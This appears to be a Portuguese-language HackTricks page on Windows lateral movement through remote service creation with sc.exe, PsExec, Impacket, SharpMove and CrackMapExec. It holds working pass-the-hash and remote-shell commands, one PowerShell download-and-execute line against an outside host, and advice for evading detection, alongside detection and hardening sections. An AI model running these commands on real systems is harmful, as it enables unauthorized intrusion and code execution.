# <span class="translation-source-anchor" id="remote-service-execution-psexec-winexec-scexec-smbexec-scmexec"></span>Execução remota de serviços (PsExec, WinExec, ScExec, SMBExec, SCMExec)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-do-they-work"></span>Como funcionam

Estas técnicas abusam remotamente do Windows Service Control Manager (SCM), através de SMB/RPC, para executar comandos num host-alvo. O Service Control Manager Remote Protocol (SCMR) é a interface baseada em RPC para configurar e controlar serviços do Windows num computador remoto. Com permissões suficientes, um operador pode criar ou reconfigurar um serviço cujo caminho do binário contenha um comando e, em seguida, iniciar esse serviço para o executar remotamente.<sup>[[5]](#references)</sup> O fluxo comum é:

1. Autenticar-se no alvo através de SMB/RPC (TCP/445); aceder ao compartilhamento ADMIN$ quando a variante escolhida precisar de preparar um ficheiro ou recuperar a saída.
2. Copiar um executável ou especificar uma linha de comandos LOLBAS que o serviço irá executar.
3. Criar um serviço remotamente através do SCM (MS-SCMR sobre \PIPE\svcctl), apontando para esse comando ou binário.
4. Iniciar o serviço para executar a carga útil e, opcionalmente, capturar stdin/stdout através de um pipe nomeado.
5. Parar o serviço e limpar (eliminar o serviço e quaisquer binários colocados no sistema).

Requirements/prereqs:
- Administrador local no alvo (SeCreateServicePrivilege) ou direitos explícitos para criar serviços no alvo.
- SMB (445) acessível e Gestão remota de serviços permitida pela firewall do host; ADMIN$ tem de estar disponível para as variantes que o utilizam para preparar um ficheiro ou recuperar a saída.
- Restrições remotas de UAC: com contas locais, a filtragem de tokens pode bloquear o acesso de administrador pela rede, a menos que se utilize a conta de Administrador integrada ou LocalAccountTokenFilterPolicy=1.
- Kerberos vs. NTLM: utilizar um nome de host/FQDN permite usar Kerberos; ligar-se através do endereço IP recorre frequentemente ao NTLM (e pode ser bloqueado em ambientes reforçados).

Se nenhuma conta de serviço for especificada, `CreateService` utiliza `LocalSystem`, que dispõe de amplos privilégios locais. Isto explica o elevado impacto de uma execução SCM bem-sucedida. Não desativa inerentemente o UAC nem o Microsoft Defender: o chamador continua a precisar de direitos SCM remotos, e os controlos de segurança do endpoint podem inspecionar ou bloquear o serviço ou a carga útil.<sup>[[7]](#references)</sup><sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="manual-scexecwinexec-via-scexe"></span>ScExec/WinExec manual através do sc.exe

O exemplo seguinte mostra uma abordagem mínima para criar um serviço. A imagem do serviço pode ser um EXE colocado no sistema ou um LOLBAS, como cmd.exe ou powershell.exe.

```cmd
:: Execute a one-liner without dropping a binary
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc

:: Drop a payload to ADMIN$ and execute it (example path)
copy payload.exe \\TARGET\ADMIN$\Temp\payload.exe
sc.exe \\TARGET create HTSvc binPath= "C:\\Windows\\Temp\\payload.exe" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc
```

Notes:
- É de esperar um erro de tempo limite ao iniciar um EXE que não seja um serviço; a execução ocorre na mesma.
- Para manter uma postura OPSEC mais discreta, prefira comandos sem ficheiros (cmd /c, powershell -enc) ou elimine os artefactos colocados no sistema.

Consulte etapas mais detalhadas em: https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="tooling-and-examples"></span>Ferramentas e exemplos

### <span class="translation-source-anchor" id="sysinternals-psexecexe"></span>PsExec.exe do Sysinternals

- Ferramenta clássica de administração que usa SMB para colocar PSEXESVC.exe em ADMIN$, instala um serviço temporário (nome padrão PSEXESVC) e encaminha E/S por pipes nomeados.
- Exemplos de uso:<sup>[[1]](#references)</sup>

```cmd
:: Interactive SYSTEM shell on remote host
PsExec64.exe -accepteula \\HOST -s -i cmd.exe

:: Run a command as a specific domain user
PsExec64.exe -accepteula \\HOST -u DOMAIN\user -p 'Passw0rd!' cmd.exe /c whoami /all

:: Customize the service name for OPSEC (-r)
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

- Você pode iniciar diretamente do Sysinternals Live via WebDAV:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

OPSEC
- Deixa eventos de instalação/desinstalação de serviço (o nome do serviço geralmente é PSEXESVC, a menos que -r seja usado) e cria C:\Windows\PSEXESVC.exe durante a execução.

### <span class="translation-source-anchor" id="impacket-psexecpy-psexec-like"></span>Impacket psexec.py (semelhante ao PsExec)

- Usa um serviço incorporado semelhante ao RemCom. Coloca um binário de serviço temporário (geralmente com nome aleatório) via ADMIN$, cria um serviço (o padrão geralmente é RemComSvc) e encaminha E/S por um pipe nomeado.

```bash
# Password auth
psexec.py DOMAIN/user:Password@HOST cmd.exe

# Pass-the-Hash
psexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST cmd.exe

# Kerberos (use tickets in KRB5CCNAME)
psexec.py -k -no-pass -dc-ip 10.0.0.10 DOMAIN/user@host.domain.local cmd.exe

# Change service name and output encoding
psexec.py -service-name HTSvc -codec utf-8 DOMAIN/user:Password@HOST powershell -nop -w hidden -c "iwr http://10.10.10.1/a.ps1|iex"
```

No Kali, os exemplos do Impacket podem estar localizados em `/usr/share/doc/python3-impacket/examples/`. Se nenhuma senha for fornecida, a ferramenta solicitará uma. O `-k` do Impacket solicita autenticação Kerberos em vez de NTLM, geralmente usando o cache de credenciais atual ou as credenciais fornecidas.

```bash
#If no password is provided, it will be prompted
./psexec.py [[domain/]username[:password]@]<targetName or address>
./psexec.py -hashes <LM:NT> administrator@10.10.10.103 #Pass-the-Hash
psexec \\192.168.122.66 -u Administrator -p 123456Ww
psexec \\192.168.122.66 -u Administrator -p '<password>' # Sysinternals PsExec password authentication
```

Artefatos
- EXE temporário em C:\Windows\ (8 caracteres aleatórios). O nome do serviço é RemComSvc por padrão, a menos que seja substituído.

### Impacket smbexec.py (SMBExec)

- Cria um serviço temporário que inicia cmd.exe e usa um pipe nomeado para E/S. Em geral, evita deixar um payload EXE completo; a execução de comandos é seminterativa.

```bash
smbexec.py DOMAIN/user:Password@HOST
smbexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral e SharpMove

- [SharpLateral](https://github.com/mertdas/SharpLateral) (C#) implementa vários métodos de movimentação lateral, incluindo execução baseada em serviço.

```cmd
SharpLateral.exe redexec HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe.exe malware.exe ServiceName
```

- [SharpMove](https://github.com/0xthirteen/SharpMove) oferece suporte à execução remota autenticada por meio do SCM e de vários outros mecanismos do Windows, incluindo modificação/criação de serviços.

```cmd
SharpMove.exe action=modsvc computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true servicename=TestService
SharpMove.exe action=startservice computername=remote.host.local servicename=TestService
```

- Você também pode usar o CrackMapExec para executar por meio de diferentes back-ends (psexec/smbexec/wmiexec):

```bash
cme smb HOST -u USER -p PASS -x "whoami" --exec-method psexec
cme smb HOST -u USER -H NTHASH -x "ipconfig /all" --exec-method smbexec
```

#### <span class="translation-source-anchor" id="scmexec-with-sharpmove"></span>Execução via SCM com SharpMove

A ação SCM cria um serviço chamado `WindowsDebug` e o aponta para um payload já presente no host remoto.<sup>[[6]](#references)</sup>

```powershell
SharpMove.exe action=scm computername=remote.host.local command="C:\windows\temp\payload.exe" servicename=WindowsDebug amsi=true
```

## <span class="translation-source-anchor" id="opsec-detection-and-artifacts"></span>OPSEC, detecção e artefatos

Artefatos típicos no host/rede ao usar técnicas semelhantes ao PsExec:
- Eventos de Segurança 4624 (Tipo de Logon 3) e 4672 (Privilégios Especiais) no destino para a conta de administrador usada.
- Eventos de Segurança 5140/5145 de Compartilhamento de Arquivos e Detalhes de Compartilhamento de Arquivos que mostram o acesso a ADMIN$ e a criação/gravação de binários de serviço (por exemplo, PSEXESVC.exe ou um .exe aleatório de 8 caracteres).
- Evento **Sistema** 7045 do Gerenciador de Controle de Serviços referente à instalação de serviço no destino: nomes como PSEXESVC, RemComSvc ou um nome personalizado (`-r` / `-service-name`). Isso comprova que um serviço foi instalado, não que sua imagem foi executada. Correlacione o carimbo de data/hora e o caminho da imagem com eventos de processo ou uma entrada correspondente de pré-busca da imagem do serviço, quando disponível.<sup>[[4]](#references)</sup>
- Sysmon 1 (Criação de processo) para services.exe ou a imagem do serviço, 3 (Conexão de rede), 11 (Criação de arquivo) em C:\Windows\, 17/18 (Canal nomeado criado/conectado) para canais como \\.\pipe\psexesvc, \\.\pipe\remcom_*, ou equivalentes aleatórios.
- Artefato de registro da EULA do Sysinternals: HKCU\Software\Sysinternals\PsExec\EulaAccepted=0x1 no host do operador (se não estiver suprimido).

Ideias para caça a ameaças
- Gere alertas para instalações de serviços cujo ImagePath inclua cmd.exe /c, powershell.exe ou locais TEMP.
- Procure criações de processos em que ParentImage seja C:\Windows\PSEXESVC.exe ou processos filhos de services.exe executados como LOCAL SYSTEM iniciando shells.
- Sinalize canais nomeados terminados em -stdin/-stdout/-stderr ou nomes de canais conhecidos de clones do PsExec.

## <span class="translation-source-anchor" id="troubleshooting-common-failures"></span>Solução de problemas comuns
- Acesso negado (5) ao criar serviços: o usuário não é realmente administrador local, há restrições remotas do UAC para contas locais ou a proteção contra adulteração do EDR está atuando no caminho do binário do serviço.
- `The network path was not found (53)` ou não foi possível conectar a ADMIN$: o firewall está bloqueando SMB/RPC ou os compartilhamentos administrativos estão desativados.
- O Kerberos falha, mas o NTLM está bloqueado: conecte-se usando o nome do host/FQDN (não o IP), verifique se os SPNs estão corretos ou forneça -k/-no-pass com tíquetes ao usar o Impacket.
- A inicialização do serviço atinge o tempo limite, mas a carga útil foi executada: isso é esperado se não for um binário de serviço real; capture a saída em um arquivo ou use smbexec para E/S em tempo real.

## <span class="translation-source-anchor" id="hardening-notes"></span>Observações sobre proteção reforçada
- O Windows 11 24H2 e o Windows Server 2025 exigem assinatura SMB por padrão para conexões de saída (e de entrada no Windows 11). Isso não impede o uso legítimo do PsExec com credenciais válidas, mas evita abusos de retransmissão SMB sem assinatura e pode afetar dispositivos que não oferecem suporte à assinatura.<sup>[[2]](#references)</sup>
- O novo bloqueio de NTLM do cliente SMB (Windows 11 24H2/Server 2025) pode impedir o fallback para NTLM ao se conectar por IP ou a servidores sem Kerberos. Em ambientes protegidos, isso interromperá o PsExec/SMBExec baseado em NTLM; use Kerberos (nome do host/FQDN) ou configure exceções, se necessário por motivos legítimos.<sup>[[2]](#references)</sup>
- Princípio do menor privilégio: reduza ao mínimo a associação ao grupo de administradores locais, prefira Just-in-Time/Just-Enough Admin, imponha o LAPS e monitore/alerte sobre instalações de serviços 7045.

## <span class="translation-source-anchor" id="see-also"></span>Veja também

- Execução remota baseada em WMI (geralmente com menos arquivos):

{{#ref}}
./wmiexec.md
{{#endref}}

- Execução remota baseada em WinRM:

{{#ref}}
./winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [PsExec - Sysinternals | Microsoft Learn](https://learn.microsoft.com/sysinternals/downloads/psexec)
- [2] [Reforço da segurança do SMB no Windows Server 2025 e no Windows 11](https://techcommunity.microsoft.com/blog/filecab/smb-security-hardening-in-windows-server-2025--windows-11/4226591)
- [3] [Usando credenciais para dominar computadores Windows - Parte 2 (PSExec e serviços)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/)
- [4] [Microsoft – Solucionar reinicializações inesperadas usando logs de eventos do sistema](https://learn.microsoft.com/en-us/troubleshoot/windows-server/performance/troubleshoot-unexpected-reboots-system-event-logs)
- [5] [Especificações abertas da Microsoft - Visão geral do protocolo remoto do Gerenciador de Controle de Serviços](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/d5bd5712-fa64-44bf-9433-3651f6a5ce97)
- [6] [GitHub - SharpMove](https://github.com/0xthirteen/SharpMove)
- [7] [Microsoft Learn - conta LocalSystem](https://learn.microsoft.com/en-us/windows/win32/services/localsystem-account)
- [8] [Microsoft Learn - função `CreateService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)

{{#include ../../banners/hacktricks-training.md}}
